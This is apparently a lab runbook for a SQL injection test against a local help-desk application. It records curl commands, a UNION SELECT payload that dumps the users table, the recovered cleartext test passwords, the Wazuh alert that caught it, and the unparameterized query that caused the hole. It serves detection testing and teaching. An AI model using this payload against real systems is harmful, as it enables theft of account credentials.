# Runbook -- SQL injection

## Tools used
- curl (sending HTTP requests with the session cookie)

## Commands executed
```
./attacks/scripts/sql_injection.sh
```
```
curl -s -c cookies.txt -X POST http://127.0.0.1:3000/login \
     -d "email=jdupont@supportdesk.local&password=User_123" -o /dev/null

curl -s -b cookies.txt -X POST http://127.0.0.1:3000/tickets/search \
     --data-urlencode "search=' UNION SELECT NULL,email,NULL,password,NULL,NULL,NULL,username,NULL,NULL,NULL FROM users-- -"
```

## Observations
- users table exfiltrated and displayed instead of the search results.
- 10 accounts recovered with cleartext passwords, including admin / Admin_123
  and helpdesk / Help_123 (admin accounts).
- The application stayed available during the attack.

## Wazuh alerts
| Rule | Level | Count | Description |
|-------|--------|--------|-------------|
| 100101 | 12 | 1 | SQL injection detected in the request body |

## Detection time
~1 second. This rule has no threshold: it fires on the very first
request containing a SQL pattern.

## Exploited weakness
The "search" field is injected directly into the SQL query
(... WHERE t.title LIKE '%${search}%'), without a prepared statement.
Aggravating weakness: passwords stored in cleartext, so directly
reusable after exfiltration.
